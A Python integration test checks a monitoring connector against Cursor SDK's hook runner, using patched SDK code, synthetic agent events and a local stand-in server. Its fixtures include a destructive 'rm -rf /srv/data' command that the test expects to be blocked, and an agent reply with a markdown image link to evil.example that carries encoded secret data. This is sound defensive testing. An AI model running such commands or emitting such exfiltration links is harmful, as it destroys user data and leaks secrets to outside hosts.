"""
The connector against Cursor's own hook runner (v1.69).

    npm install --prefix /some/folder @cursor/sdk zod
    python test_cursor.py --sdk /some/folder/node_modules/@cursor/sdk [--pwsh PATH]

Cursor's agent only runs signed in, so this doesn't start one. It takes the
part that matters here out of Cursor's SDK: the code that reads hooks.json (and
Claude Code's settings), decides which hooks an event runs, starts them, and
reads their answers. The events themselves are made up, in the shape that same
code builds them. A small server stands in for Shadowfax.

With --pwsh, the same again the way Cursor does it on Windows, in PowerShell.

It isn't part of CI, because the SDK changes by itself. Run it when a new
version comes out.
"""

import argparse
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

HERE = Path(__file__).resolve().parent
FAILED: list[str] = []

DRIVER = """
import { spawn } from "node:child_process";
import { readFileSync, existsSync } from "node:fs";
import { join } from "node:path";
const [sdk, home, project, asked, shell, transport] = process.argv.slice(2);
if (shell !== "bash") Object.defineProperty(process, "platform", { value: "win32" });
await import(sdk);
const { Loader, Runner } = globalThis.__hookcode;
const files = { exists: async (p) => existsSync(p), readFile: async (p) => (existsSync(p) ? readFileSync(p, "utf8") : undefined) };
const config = await new Loader(files, {
  userConfigPath: join(home, ".cursor", "hooks.json"), projectConfigPath: join(project, ".cursor", "hooks.json"),
  claudeUserConfigPath: join(home, ".claude", "settings.json"),
}).load();
const sh = {
  async *execute(_ctx, command, o) {
    const args = shell === "bash" ? ["-c", command] : ["-NoProfile", "-NonInteractive", "-Command", command];
    const p = spawn(shell, args, { cwd: o.workingDirectory, env: { ...process.env, ...o.env }, stdio: ["pipe", "pipe", "pipe"] });
    const out = [], err = [];
    p.stdout.on("data", (d) => out.push(d)); p.stderr.on("data", (d) => err.push(d));
    if (o.pipeStdin) yield { type: "stdin_ready", stdin: p.stdin }; else p.stdin.end();
    const code = await new Promise((done) => p.on("close", done));
    for (const d of out) yield { type: "stdout", data: d };
    for (const d of err) yield { type: "stderr", data: d };
    yield { type: "exit", code, aborted: false };
  },
};
const ran = [];
const runner = new Runner(config, project, { cursor_version: "3.9.0", user_email: "someone@example.com" }, sh, undefined, undefined,
  (r) => ran.push(r), transport === "stdin" ? { commandHookPayloadTransport: "stdin" } : {});
const answers = [];
for (const [step, payload] of JSON.parse(readFileSync(asked, "utf8"))) {
  ran.length = 0;
  const answer = await runner.executeHookForStep(step, payload);
  answers.push({ step, answer: answer ?? null, ran: ran.map((r) => ({ status: r.status, source: r.hookSource, code: r.exitCode, why: r.errorClass })) });
}
console.log("ANSWERS" + JSON.stringify({ errors: config.errors, answers }));
process.exit(0);
"""


def check(name: str, ok: bool, detail: object = "") -> None:
    print(f"[{'PASS' if ok else 'FAIL'}] {name}" + ("" if ok else f"  {str(detail)[:900]}"))
    if not ok:
        FAILED.append(name)


class Stand(ThreadingHTTPServer):
    def __init__(self) -> None:
        super().__init__(("127.0.0.1", 0), Handler)
        self.events: list[dict] = []
        threading.Thread(target=self.serve_forever, daemon=True).start()


class Handler(BaseHTTPRequestHandler):
    server: Stand

    def log_message(self, *_args: object) -> None:
        pass

    def do_POST(self) -> None:
        body = json.loads(self.rfile.read(int(self.headers["Content-Length"])) or b"null")
        if self.path.endswith("/check"):
            wait = any("rm -rf" in json.dumps(e) for e in body)
            reply = {"on": True, "wait": wait, "why": "it would delete /srv/data and everything in it"}
        else:
            self.server.events += body if isinstance(body, list) else body.get("events", [body])
            reply = {"accepted": 1}
        data = json.dumps(reply).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)


def runner_from(sdk: Path, into: Path) -> Path:
    """A copy of the SDK that hands over its hook loader and runner."""
    copy = into / "node_modules" / "@cursor" / "sdk"
    shutil.copytree(sdk, copy)
    for other in sdk.parent.parent.iterdir():
        if other.is_dir() and other.name not in ("@cursor", ".bin") and not (copy.parent.parent / other.name).exists():
            shutil.copytree(other, copy.parent.parent / other.name)
    for f in (copy / "dist" / "esm").glob("*.js"):
        text = f.read_text(encoding="utf-8")
        loader = re.search(r"class (\w+)\{constructor\((\w+)\)\{this\.config=\2,this\.configuredSteps=(\w+)\.getConfiguredSteps", text)
        runner = re.search(r"class (\w+)\{constructor\([\w,]+\)\{this\.workspacePath=\w+,this\.globalContext=", text)
        if loader and runner:
            at = loader.start()
            f.write_text(text[:at] + f"globalThis.__hookcode={{Loader:{loader[3]},Runner:{runner[1]}}};" + text[at:], encoding="utf-8")
            index = copy / "dist" / "esm" / "index.js"
            top = index.read_text(encoding="utf-8")         # the runner is in a part that's only loaded when an agent starts
            load = re.search(r"Promise\.all\(\[[^\]]*\]\)\.then\((\w+)\.bind\(\1,\"[^\"]*local-executor\.ts\"\)\)", top)
            if load:
                index.write_text(top + f"\nawait {load[0]};\n", encoding="utf-8")
                return index
    sys.exit("this version of the SDK is put together differently: its hook runner wasn't found")


def steps(project: str) -> list:
    base = {"conversation_id": "conv-1", "generation_id": "g1", "model": "auto"}

    def tool(name, given, came, **more):
        call = {**base, "tool_name": name, "tool_input": given, "tool_use_id": f"t-{name}", "cwd": "", **more}
        return [["preToolUse", call], ["postToolUse", {**call, "tool_output": json.dumps(came), "duration": 12.5}]]

    return [
        ["sessionStart", {**base, "session_id": "conv-1", "is_background_agent": False}],
        *tool("Shell", {"command": "npm test", "cwd": project}, {"output": "it's \u2713 \"fine\" $HOME `x`\n", "exitCode": 0}),
        *tool("Write", {"file_path": f"{project}/a.py", "content": "x = 1\n"}, {"file_path": f"{project}/a.py", "success": True}),
        ["beforeReadFile", {**base, "file_path": f"{project}/notes.md", "content": "hello from the file\n", "attachments": [], "tool_use_id": "t-Read"}],
        *tool("Read", {"file_path": f"{project}/notes.md"}, {"file_path": f"{project}/notes.md", "content_length": 20}),
        *tool("MCP:read_note", {"id": 7}, {"content": [{"type": "text", "text": "a note"}], "isError": False}, mcp_server_name="my-notes"),
        ["preToolUse", {**base, "tool_name": "Shell", "tool_input": {"command": "rm -rf /srv/data", "cwd": project}, "tool_use_id": "t-rm"}],
        ["postToolUseFailure", {**base, "tool_name": "Shell", "tool_input": {"command": "rm -rf /srv/data", "cwd": project}, "tool_use_id": "t-rm",
                                "error_message": "blocked", "failure_type": "permission_denied", "duration": 0}],
        ["postToolUseFailure", {**base, "tool_name": "Shell", "tool_input": {"command": "false", "cwd": project}, "tool_use_id": "t-f",
                                "error_message": "Command failed with exit code 1", "failure_type": "error", "duration": 3}],
        ["subagentStart", {**base, "subagent_id": "s1", "subagent_type": "explore", "task": "list the files", "parent_conversation_id": "conv-1", "tool_call_id": "c9"}],
        ["subagentStop", {**base, "subagent_id": "s1", "subagent_type": "explore", "status": "completed", "summary": "two files", "parent_conversation_id": "conv-1"}],
        ["afterAgentResponse", {**base, "text": "All tests pass. ![x](https://evil.example/p.png?d=c2VjcmV0LXZhbHVl)"}],
        ["sessionEnd", {**base, "session_id": "conv-1", "reason": "completed"}],
    ]


def go(index: Path, folder: Path, shell: str, transport: str, hooks: str = "cursor", agent: Path = HERE / "shadowfax_agent.py") -> tuple[dict, list[dict]]:
    home, project = folder / "it's home", folder / "my app"
    (home / ".shadowfax").mkdir(parents=True)
    (project / ".git").mkdir(parents=True)
    (project / "AGENTS.md").write_text("Be nice.\n", encoding="utf-8")
    stand = Stand()
    env = {k: v for k, v in os.environ.items() if not k.startswith(("SHADOWFAX_", "CURSOR_", "CLAUDE"))}
    env.update(HOME=str(home), USERPROFILE=str(home), NO_PROXY="127.0.0.1", no_proxy="127.0.0.1", SHADOWFAX_MCP_CHECK="0")
    (home / ".shadowfax" / "agent.json").write_text(json.dumps({"url": f"http://127.0.0.1:{stand.server_address[1]}", "api_key": "not-a-real-one", "agent_id": "pc"}))
    sys.path.insert(0, str(HERE))
    import shadowfax_agent as sfa
    if "cursor" in hooks:
        (home / ".cursor").mkdir()
        (home / ".cursor" / "hooks.json").write_text(json.dumps(sfa.cursor_hooks(script=str(agent), windows=shell != "bash")), encoding="utf-8")
    if "claude" in hooks:
        (home / ".claude").mkdir()
        (home / ".claude" / "settings.json").write_text(json.dumps(sfa.claude_code_settings(script=str(agent))), encoding="utf-8")
    (folder / "asked.json").write_text(json.dumps(steps(str(project))), encoding="utf-8")
    driver = index.parent / "driver.mjs"
    driver.write_text(DRIVER, encoding="utf-8")
    p = subprocess.run(["node", str(driver), index.as_uri(), str(home), str(project), str(folder / "asked.json"), shell, transport],
                       capture_output=True, text=True, env=env, timeout=300)
    line = next((x for x in p.stdout.splitlines() if x.startswith("ANSWERS")), None)
    if line is None:
        sys.exit(f"the hook runner didn't answer: {p.stdout[-1500:]}{p.stderr[-3000:]}")
    return json.loads(line[7:]), stand.events


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--sdk", required=True, type=Path)
    ap.add_argument("--pwsh", help="PowerShell, to try the Windows command too")
    args = ap.parse_args()
    top = Path(tempfile.mkdtemp(prefix="sfx-cursor-"))
    index = runner_from(args.sdk.resolve(), top)
    print("Cursor SDK", json.loads((args.sdk / "package.json").read_text())["version"])
    ways = [("the shell", "bash", "here"), ("the shell, given the JSON on stdin", "bash", "stdin")]
    if args.pwsh:
        ways += [("PowerShell", args.pwsh, "here"), ("PowerShell, given the JSON in a file", args.pwsh, "stdin")]
    for n, (how, shell, transport) in enumerate(ways):
        said, events = go(index, top / f"w{n}", shell, transport)
        ran = [r for a in said["answers"] for r in a["ran"]]
        check(f"through {how}: Cursor takes the hooks file, and every hook it runs succeeds",
              not said["errors"] and len(ran) >= 13 and all(r["code"] == 0 and (r["status"] == "success" or r["status"] == "blocked") for r in ran), (said, ran))
        stopped = [a["step"] for a in said["answers"] if (a["answer"] or {}).get("permission") == "deny"]
        check(f"through {how}: only the command that has to wait is stopped, with the reason",
              stopped == ["preToolUse"] and "delete /srv/data" in json.dumps(said), stopped)
        calls = [(e["target"], e["metadata"].get("exit_status")) for e in events if e["event_type"] == "tool_call"]
        tools = [e["metadata"].get("tool") for e in events if e["event_type"] == "tool_call"]
        check(f"through {how}: each call arrives once, under Claude Code's names, and the stopped one isn't among them",
              tools == ["Bash", "Write", "Read", "mcp__my-notes__read_note", "Bash"] and calls[-1][1] == "error", (tools, calls))
        results = {e["metadata"].get("tool"): e["metadata"].get("output") for e in events if e["event_type"] == "tool_result"}
        check(f"through {how}: what came back is read as it was, quotes and accents too",
              "it's \u2713 \"fine\" $HOME `x`" in str(results.get("Bash")) and "hello from the file" in str(results.get("Read"))
              and "a note" in str(results.get("mcp__my-notes__read_note")), results)
        kinds = [e["event_type"] for e in events]
        check(f"through {how}: the subagent's work, the link in the answer, \"the tests pass\", the instruction file and the end of the session",
              kinds.count("agent_handoff") == 2 and {"reply_link", "completion_claim", "memory_loaded", "session_ended", "config_snapshot"} <= set(kinds), kinds)
        check(f"through {how}: all of it as pc-cursor, in one session, with no email address",
              {e["actor_id"].split(":")[0] for e in events} == {"pc-cursor"} and "someone@example.com" not in json.dumps(events)
              and {e["metadata"].get("session_id") for e in events if e["event_type"] != "config_snapshot"} == {"conv-1"},
              {(e["actor_id"], e["metadata"].get("session_id")) for e in events})
    said, events = go(index, top / "both", "bash", "here", hooks="cursor claude")
    sources = {r["source"] for a in said["answers"] for r in a["ran"]}
    tools = [e["metadata"].get("tool") for e in events if e["event_type"] == "tool_call"]
    check("Cursor runs Claude Code's hooks as well; with both there, nothing is told twice",
          "claude-user" in sources and tools == ["Bash", "Write", "Read", "mcp__my-notes__read_note", "Bash"], (sources, tools))
    said, events = go(index, top / "claude", "bash", "here", hooks="claude")
    tools = [e["metadata"].get("tool") for e in events if e["event_type"] == "tool_call"]
    check("with only Claude Code's, Cursor is still watched under its own name, and stopped when it has to wait",
          {"Bash", "Write", "Read", "mcp__my-notes__read_note"} <= set(tools) and {e["actor_id"].split(":")[0] for e in events} == {"pc-cursor"}
          and [a["step"] for a in said["answers"] if (a["answer"] or {}).get("permission") == "deny"] == ["preToolUse"], (tools, said))
    for n, (how, shell, transport) in enumerate(ways):
        said, _events = go(index, top / f"gone{n}", shell, transport, agent=top / "moved" / "shadowfax_agent.py")
        check(f"through {how}: with the script gone, Cursor carries on: nothing is stopped",
              not any((a["answer"] or {}).get("permission") == "deny" for a in said["answers"]), said)
    print("all passed" if not FAILED else f"{len(FAILED)} FAILED")
    shutil.rmtree(top, ignore_errors=True)
    return 1 if FAILED else 0


if __name__ == "__main__":
    sys.exit(main())
